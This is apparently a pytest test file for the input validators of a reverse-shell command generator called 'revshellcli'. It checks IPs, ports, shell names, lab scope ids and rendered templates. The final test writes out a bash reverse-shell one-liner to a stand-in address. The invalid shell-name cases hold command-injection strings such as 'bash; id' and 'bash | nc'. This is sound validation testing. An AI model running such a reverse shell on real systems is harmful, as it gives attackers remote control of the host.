"""Validator unit tests: IP, port, shell, scope ids, hosts, rendered gate."""
import pytest

from revshellcli.errors import ValidationError
from revshellcli.validators import (validate_host_entry, validate_ip,
                                    validate_port, validate_rendered_text,
                                    validate_scope_id, validate_shell_name)


@pytest.mark.parametrize("value", ["192.0.2.1", "10.0.0.5", "2001:db8::1", "127.0.0.1"])
def test_valid_ips(value):
    assert validate_ip(value) == value


@pytest.mark.parametrize("value", ["localhost", "example.com", "999.1.1.1", "", "192.0.2.1:4444", "192.0.2"])
def test_invalid_ips(value):
    with pytest.raises(ValidationError):
        validate_ip(value)


@pytest.mark.parametrize("value", ["1", 1, 4444, "65535"])
def test_valid_ports(value):
    assert validate_port(value) == int(value)


@pytest.mark.parametrize("value", ["0", "65536", "-1", "abc", ""])
def test_invalid_ports(value):
    with pytest.raises(ValidationError):
        validate_port(value)


@pytest.mark.parametrize("value", ["bash", "sh", "/bin/bash", "cmd.exe", "pwsh"])
def test_valid_shells(value):
    assert validate_shell_name(value) == value


@pytest.mark.parametrize("value", ["bash; id", "bash | nc", "", "ba sh", "$(cmd)", "x" * 65])
def test_invalid_shells(value):
    with pytest.raises(ValidationError):
        validate_shell_name(value)


@pytest.mark.parametrize("value", ["lab1", "a", "test-scope-2"])
def test_valid_scope_ids(value):
    assert validate_scope_id(value) == value


@pytest.mark.parametrize("value", ["Lab1", "lab 1", "lab_1", "-lab", "lab--1", "lab/1", ""])
def test_invalid_scope_ids(value):
    with pytest.raises(ValidationError):
        validate_scope_id(value)


def test_host_entries():
    assert validate_host_entry("192.0.2.1") == "192.0.2.1"
    assert validate_host_entry("192.0.2.0/24") == "192.0.2.0/24"
    for bad in ["example.com", "192.0.2.0/33", "not-a-host"]:
        with pytest.raises(ValidationError):
            validate_host_entry(bad)


def test_rendered_text_gate():
    # unfilled known placeholder is rejected
    with pytest.raises(ValidationError):
        validate_rendered_text("bash -i >& /dev/tcp/{ip}/4444", ["ip"])
    validate_rendered_text("bash -i >& /dev/tcp/192.0.2.1/4444", ["ip"])
